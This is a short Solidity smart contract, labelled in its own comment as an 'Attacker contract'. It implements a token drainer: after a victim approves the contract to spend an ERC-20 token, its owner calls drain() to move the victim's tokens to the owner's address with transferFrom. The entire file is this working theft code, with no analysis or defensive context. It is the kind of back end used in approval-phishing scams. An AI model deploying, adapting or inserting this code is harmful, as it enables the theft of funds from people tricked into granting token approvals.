// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20D { function transferFrom(address, address, uint256) external returns (bool); }

/// Attacker contract: once a victim approves it, the owner pulls the victim's tokens.
contract Drainer {
    address public owner;
    constructor() { owner = msg.sender; }
    function drain(address token, address victim, uint256 amount) external {
        require(msg.sender == owner, "owner");
        IERC20D(token).transferFrom(victim, owner, amount);
    }
}
